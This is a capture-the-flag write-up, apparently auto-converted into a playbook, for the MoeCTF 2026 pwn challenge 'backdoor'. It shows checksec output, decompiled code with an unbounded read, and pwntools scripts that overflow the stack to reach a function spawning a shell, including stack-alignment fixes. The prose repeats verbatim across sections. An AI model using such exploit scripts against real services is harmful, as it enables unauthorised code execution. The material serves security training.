# backdoor - WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5D7DA8B27C5BD232`
> Repository: XDSEC/MoeCTF_2026
> Original path: writeups/jcshan709/writeup/backdoor.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/jcshan709/writeup/backdoor.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

拿到题目后，先执行一次checksec获取基本信息。 可以看到，PIE没有开启，这意味着反编译得到的地址和程序运行时实际装载的地址是相同的， 从而可以轻易地通过IDA等反编译工具得到后门函数的运行期地址。

## Concept

拿到题目后，先执行一次checksec获取基本信息。 可以看到，PIE没有开启，这意味着反编译得到的地址和程序运行时实际装载的地址是相同的， 从而可以轻易地通过IDA等反编译工具得到后门函数的运行期地址。

## Objective

Reproduce the documented solution for backdoor - WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- checksec
- IDA Pro 反编译
- IDA Pro 反编译 (command 2)
- 第一次编写 Exploit

## Tools

python, pwntools, checksec, file, ida

## Phases

### analysis: checksec

拿到题目后，先执行一次checksec获取基本信息。 可以看到，PIE没有开启，这意味着反编译得到的地址和程序运行时实际装载的地址是相同的， 从而可以轻易地通过IDA等反编译工具得到后门函数的运行期地址。

```bash
checksec --file=pwn
Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

### analysis: IDA Pro 反编译

通过 *IDA Pro* 反编译后，我们得到了main函数的伪代码，如下： 显然应该从vuln入手。 双击vuln，阅读其代码： 注意到第二次输入的内容长度由我们控制，并且未加以限制，于是我们可以向buf中写入过量内容导致溢出。 IDA Pro* 在反编译的同时给出了局部变量的栈偏移信息。 可以看到，buf位于rbp-40h位置上， 如果我们额外写入，就会覆盖到rbp指向的地址和更高地址上的内容。 程序运行时，栈帧的结构大致如下表（假设当前函数为callee，调用者为caller）： 由此可知，如果我们写入了 $80$ 字节的内容，就能覆盖掉旧rbp以及返回地址。在这里，我们仅需关心返回地址即可。

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(a1: argc, a2: argv, a3: envp);
  vuln();
  return 0;
}
```

### analysis: IDA Pro 反编译 (command 2)

通过 *IDA Pro* 反编译后，我们得到了main函数的伪代码，如下： 显然应该从vuln入手。 双击vuln，阅读其代码： 注意到第二次输入的内容长度由我们控制，并且未加以限制，于是我们可以向buf中写入过量内容导致溢出。 IDA Pro* 在反编译的同时给出了局部变量的栈偏移信息。 可以看到，buf位于rbp-40h位置上， 如果我们额外写入，就会覆盖到rbp指向的地址和更高地址上的内容。 程序运行时，栈帧的结构大致如下表（假设当前函数为callee，调用者为caller）： 由此可知，如果我们写入了 $80$ 字节的内容，就能覆盖掉旧rbp以及返回地址。在这里，我们仅需关心返回地址即可。

```c
ssize_t vuln()
{
  int v1; // [rsp+Ch] [rbp-44h] BYREF
  _BYTE buf[64]; // [rsp+10h] [rbp-40h] BYREF

  puts(s: aMaybeIfYouGive);
  puts(s: "So how many do you want to give?");
  __isoc99_scanf(a1: "%d", &v1);
  puts(s: "Now plz give it to me");
  if ( v1 <= 0 )
  {
    puts(s: "Don't get cute with me and I am not the genie.");
    exit(status: 0);
  }
  return read(fd: 0, buf, nbytes: v1);
}
```

### exploitation: 第一次编写 Exploit

有了以上分析，我们不难写出第一版的 exploit 代码： 运行！拿到shell了......吗？ 这时候，你随便输入一个命令就会发现，程序直接报了SIGSEGV崩掉了。（恭喜你踩了每个pwn初学者必踩的坑） 这是为何？

```python
from pwn import *
context(os='linux', arch='amd64')

port = 0
r = remote('localhost', port) if port != 0 else process('./pwn')
win = 0x401209

r.sendlineafter(b'So how many do you want to give?\n', f'{0x50}'.encode())
r.send(b'A' * 0x48 + p64(win))
r.interactive()
```

### analysis: 函数序言与尾声

注：pop rbp; ret两条指令有时会写成单个leave指令，二者是等价的。 以上内容摘自x86_64汇编语言教程

```asm
; 标准函数序言
my_function:
    push rbp           ; 保存调用者的 rbp
    mov  rbp, rsp      ; 设置当前函数的基址
    sub  rsp, N        ; 分配 N 字节局部变量空间
    ; ...
    ; 函数体
    ; ...
    mov  rsp, rbp      ; 撤销局部变量空间（函数尾声开始）
    pop  rbp           ; 恢复调用者的 rbp
    ret                ; 返回
```

### analysis: 函数序言与尾声 (command 2)

注：pop rbp; ret两条指令有时会写成单个leave指令，二者是等价的。 以上内容摘自x86_64汇编语言教程

Documented artifact:
flowchart TD
subgraph Frame[栈帧布局 从高地址到低地址]
    Arg[调用者参数] --> Ret[返回地址]
    Ret --> SavedRBP[保存的 rbp]
    SavedRBP --> Local1[局部变量 1]
    Local1 --> Local2[局部变量 ...]
    Local2 --> LocalN[局部变量 N]
end

### analysis: 跳过函数序言的`push`指令

在*IDA Pro*中查看backdoor的反汇编结果，如下： 函数入口的地址为0x401209，跳过push指令则应将地址修正为0x40120E，修正后的 exploit 如下： 成功拿下flag！

```asm
.text:0000000000401209 backdoor        proc near
.text:0000000000401209 ; __unwind {
.text:0000000000401209                 endbr64
.text:000000000040120D                 push    rbp
.text:000000000040120E                 mov     rbp, rsp
.text:0000000000401211                 lea     rax, s          ; "If it's enough,you can get anything you"...
.text:0000000000401218                 mov     rdi, rax        ; s
.text:000000000040121B                 call    _puts
.text:0000000000401220                 lea     rax, command    ; "/bin/sh"
.text:0000000000401227                 mov     rdi, rax        ; command
.text:000000000040122A                 call    _system
.text:000000000040122F                 nop
.text:0000000000401230                 pop     rbp
.text:0000000000401231                 retn
.text:0000000000401231 ; } // starts at 401209
.text:0000000000401231 backdoor        endp
```

### analysis: 跳过函数序言的`push`指令 (command 2)

在*IDA Pro*中查看backdoor的反汇编结果，如下： 函数入口的地址为0x401209，跳过push指令则应将地址修正为0x40120E，修正后的 exploit 如下： 成功拿下flag！

```python
from pwn import *
context(os='linux', arch='amd64')

port = 0
r = remote('localhost', port) if port != 0 else process('./pwn')
win = 0x40120E

r.sendlineafter(b'So how many do you want to give?\n', f'{0x50}'.encode())
r.send(b'A' * 0x48 + p64(win))
r.interactive()
```

### analysis: 跳过函数序言的`push`指令 (command 3)

在*IDA Pro*中查看backdoor的反汇编结果，如下： 函数入口的地址为0x401209，跳过push指令则应将地址修正为0x40120E，修正后的 exploit 如下： 成功拿下flag！

```bash
cat flag
<REDACTED_FLAG>
```

### analysis: 在中间插入一个`ret`指令

我们知道，ret指令的原理是从栈上pop一个地址并跳转， 那么我们如插入一个ret指令的地址，再在其后面接上目标地址，就能解决16字节对齐问题了！ 使用ROPgadget工具查找一下可用的ret指令： 修改一下 exploit： 成功拿下flag！

```bash
ROPgadget --bin pwn --only ret
Gadgets information
============================================================
0x000000000040101a : ret
0x000000000040105a : ret 0xffff

Unique gadgets found: 2
```

### analysis: 在中间插入一个`ret`指令 (command 2)

我们知道，ret指令的原理是从栈上pop一个地址并跳转， 那么我们如插入一个ret指令的地址，再在其后面接上目标地址，就能解决16字节对齐问题了！ 使用ROPgadget工具查找一下可用的ret指令： 修改一下 exploit： 成功拿下flag！

```python
from pwn import *
context(os='linux', arch='amd64')

port = 0
r = remote('localhost', port) if port != 0 else process('./pwn')
win = 0x401209
ret = 0x40101A

r.sendlineafter(b'So how many do you want to give?\n', f'{0x58}'.encode())
r.send(b'A' * 0x48 + p64(ret) + p64(win))
r.interactive()
```

### analysis: 在中间插入一个`ret`指令 (command 3)

我们知道，ret指令的原理是从栈上pop一个地址并跳转， 那么我们如插入一个ret指令的地址，再在其后面接上目标地址，就能解决16字节对齐问题了！ 使用ROPgadget工具查找一下可用的ret指令： 修改一下 exploit： 成功拿下flag！

```bash
cat flag
<REDACTED_FLAG>
```

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `writeups/jcshan709/writeup/backdoor.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/writeups/jcshan709/writeup/backdoor.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
